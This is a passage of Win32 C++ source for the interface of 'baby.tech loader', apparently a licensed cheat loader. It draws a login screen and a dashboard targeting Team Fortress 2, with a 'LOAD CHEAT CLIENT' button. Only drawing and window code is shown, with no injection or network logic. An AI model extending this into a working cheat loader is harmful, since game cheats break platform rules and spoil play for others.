                SelectObject(memDC, g_hFontSmall);
                TextOutA(memDC, 25, 75, "Please enter your license credentials to connect.", 49);

                // Username field
                COLORREF userBorder = (g_nFocusedField == 1) ? Style::AccentColor : Style::BorderColor;
                DrawBorderedRect(memDC, rcUserLogin.left, rcUserLogin.top, rcUserLogin.right - rcUserLogin.left, rcUserLogin.bottom - rcUserLogin.top, Style::InputColor, userBorder);
                if (!g_strUsername.empty())
                {
                    SetTextColor(memDC, Style::TextColor);
                    SelectObject(memDC, g_hFontNormal);
                    std::string outStr = g_strUsername + ((g_nFocusedField == 1 && bCursorBlink) ? "|" : "");
                    TextOutA(memDC, rcUserLogin.left + 10, rcUserLogin.top + 8, outStr.c_str(), (int)outStr.length());
                }
                else
                {
                    SetTextColor(memDC, RGB(90, 90, 90));
                    SelectObject(memDC, g_hFontNormal);
                    std::string outStr = (g_nFocusedField == 1 && bCursorBlink) ? "|" : "Username";
                    TextOutA(memDC, rcUserLogin.left + 10, rcUserLogin.top + 8, outStr.c_str(), (int)outStr.length());
                }

                // Password field
                COLORREF passBorder = (g_nFocusedField == 2) ? Style::AccentColor : Style::BorderColor;
                DrawBorderedRect(memDC, rcPassLogin.left, rcPassLogin.top, rcPassLogin.right - rcPassLogin.left, rcPassLogin.bottom - rcPassLogin.top, Style::InputColor, passBorder);
                if (!g_strPassword.empty())
                {
                    SetTextColor(memDC, Style::TextColor);
                    SelectObject(memDC, g_hFontNormal);
                    std::string outStr(g_strPassword.length(), '*');
                    if (g_nFocusedField == 2 && bCursorBlink) outStr += "|";
                    TextOutA(memDC, rcPassLogin.left + 10, rcPassLogin.top + 8, outStr.c_str(), (int)outStr.length());
                }
                else
                {
                    SetTextColor(memDC, RGB(90, 90, 90));
                    SelectObject(memDC, g_hFontNormal);
                    std::string outStr = (g_nFocusedField == 2 && bCursorBlink) ? "|" : "Password";
                    TextOutA(memDC, rcPassLogin.left + 10, rcPassLogin.top + 8, outStr.c_str(), (int)outStr.length());
                }

                // Login Button
                COLORREF btnBG = g_bHoveringButton ? RGB(32, 32, 32) : RGB(22, 22, 22);
                COLORREF btnBorder = g_bHoveringButton ? Style::AccentColor : Style::BorderColor;
                DrawBorderedRect(memDC, rcLoginBtn.left, rcLoginBtn.top, rcLoginBtn.right - rcLoginBtn.left, rcLoginBtn.bottom - rcLoginBtn.top, btnBG, btnBorder);

                if (g_bHoveringButton)
                {
                    HBRUSH hBtnAccent = CreateSolidBrush(Style::AccentColor);
                    RECT rcBtnLine = { rcLoginBtn.left + 2, rcLoginBtn.top + 2, rcLoginBtn.right - 2, rcLoginBtn.top + 4 };
                    FillRect(memDC, &rcBtnLine, hBtnAccent);
                    DeleteObject(hBtnAccent);
                }

                SetTextColor(memDC, g_bHoveringButton ? Style::AccentColor : Style::TextColor);
                SelectObject(memDC, g_hFontTitle);
                SIZE textSz;
                std::string btnText = g_bIsLoading ? "CONNECTING..." : "LOGIN";
                GetTextExtentPoint32A(memDC, btnText.c_str(), (int)btnText.length(), &textSz);
                TextOutA(memDC, rcLoginBtn.left + (300 - textSz.cx) / 2, rcLoginBtn.top + (25 - textSz.cy) / 2, btnText.c_str(), (int)btnText.length());

                // Status text at very bottom
                SetTextColor(memDC, Style::TextColor);
                SelectObject(memDC, g_hFontNormal);
                TextOutA(memDC, 25, 235, g_strStatusText.c_str(), (int)g_strStatusText.length());
            }
            else if (g_LoaderState == STATE_DASHBOARD)
            {
                SetTextColor(memDC, Style::TextColor);
                SelectObject(memDC, g_hFontTitle);
                TextOutA(memDC, 25, 55, "CLIENT DASHBOARD", 16);

                SetTextColor(memDC, Style::GrayText);
                SelectObject(memDC, g_hFontNormal);
                std::string welcomeStr = "Session active: " + g_strUsername;
                TextOutA(memDC, 25, 80, welcomeStr.c_str(), (int)welcomeStr.length());
                TextOutA(memDC, 25, 100, "Target Module: Team Fortress 2 (tf2_win64.exe)", 46);
                
                std::string remaining = GetLicenseTimeRemaining(g_strLicenseExpiresAt);
                std::string licenseStr = "License remaining: " + remaining;
                TextOutA(memDC, 25, 120, licenseStr.c_str(), (int)licenseStr.length());

                SetTextColor(memDC, Style::TextColor);
                TextOutA(memDC, 25, 142, g_strStatusText.c_str(), (int)g_strStatusText.length());

                // Load Cheat Client button
                COLORREF btnBG = g_bHoveringButton ? RGB(32, 32, 32) : RGB(22, 22, 22);
                COLORREF btnBorder = g_bHoveringButton ? Style::AccentColor : Style::BorderColor;
                DrawBorderedRect(memDC, rcDashboardLoadBtn.left, rcDashboardLoadBtn.top, rcDashboardLoadBtn.right - rcDashboardLoadBtn.left, rcDashboardLoadBtn.bottom - rcDashboardLoadBtn.top, btnBG, btnBorder);

                if (g_bHoveringButton)
                {
                    HBRUSH hBtnAccent = CreateSolidBrush(Style::AccentColor);
                    RECT rcBtnLine = { rcDashboardLoadBtn.left + 2, rcDashboardLoadBtn.top + 2, rcDashboardLoadBtn.right - 2, rcDashboardLoadBtn.top + 4 };
                    FillRect(memDC, &rcBtnLine, hBtnAccent);
                    DeleteObject(hBtnAccent);
                }

                SetTextColor(memDC, g_bHoveringButton ? Style::AccentColor : Style::TextColor);
                SelectObject(memDC, g_hFontTitle);
                SIZE textSz;
                std::string btnText = g_bIsLoading ? "LOADING payload..." : "LOAD CHEAT CLIENT";
                GetTextExtentPoint32A(memDC, btnText.c_str(), (int)btnText.length(), &textSz);
                TextOutA(memDC, rcDashboardLoadBtn.left + (300 - textSz.cx) / 2, rcDashboardLoadBtn.top + (45 - textSz.cy) / 2, btnText.c_str(), (int)btnText.length());

                // Progress Loading bar
                if (g_flLoadProgress > 0.0f)
                {
                    int barMaxW = WINDOW_WIDTH - 60;
                    int barW = static_cast<int>(g_flLoadProgress * barMaxW);
                    DrawBorderedRect(memDC, 30, 225, barMaxW, 10, RGB(25, 25, 25), Style::BorderColor);
                    if (barW > 0)
                    {
                        HBRUSH hBarFill = CreateSolidBrush(Style::AccentColor);
                        RECT rcBarFill = { 32, 227, 32 + barW - 4, 233 };
                        FillRect(memDC, &rcBarFill, hBarFill);
                        DeleteObject(hBarFill);
                    }
                }
            }

            BitBlt(hdc, 0, 0, WINDOW_WIDTH, WINDOW_HEIGHT, memDC, 0, 0, SRCCOPY);

            SelectObject(memDC, oldBM);
            DeleteObject(memBM);
            DeleteDC(memDC);

            EndPaint(hWnd, &ps);
        }
        return 0;

    case WM_DESTROY:
        if (g_hFontTitle) DeleteObject(g_hFontTitle);
        if (g_hFontNormal) DeleteObject(g_hFontNormal);
        if (g_hFontSmall) DeleteObject(g_hFontSmall);
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProc(hWnd, message, wParam, lParam);
}

// Entry Point
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow)
{
    WNDCLASSEXA wc = {};
    wc.cbSize = sizeof(WNDCLASSEXA);
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInstance;
    wc.hIcon = LoadIcon(nullptr, IDI_APPLICATION);
    wc.hCursor = LoadCursor(nullptr, IDC_ARROW);
    wc.lpszClassName = "babyLoaderClass";

    if (!RegisterClassExA(&wc))
    {
        MessageBoxA(nullptr, "Class Registration Failed!", "Error", MB_ICONERROR);
        return 1;
    }

    int screenW = GetSystemMetrics(SM_CXSCREEN);
    int screenH = GetSystemMetrics(SM_CYSCREEN);
    int posX = (screenW - WINDOW_WIDTH) / 2;
    int posY = (screenH - WINDOW_HEIGHT) / 2;

    g_hWnd = CreateWindowExA(
        WS_EX_APPWINDOW,
        "babyLoaderClass",
        "baby.tech loader",
        WS_POPUP,
        posX, posY,
        WINDOW_WIDTH, WINDOW_HEIGHT,
        nullptr, nullptr,
        hInstance, nullptr
    );

    if (!g_hWnd)
    {
        MessageBoxA(nullptr, "Window Creation Failed!", "Error", MB_ICONERROR);
        return 1;
    }

    ShowWindow(g_hWnd, nCmdShow);
    UpdateWindow(g_hWnd);

    MSG msg;
    while (GetMessage(&msg, nullptr, 0, 0))
    {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    return (int)msg.wParam;
}
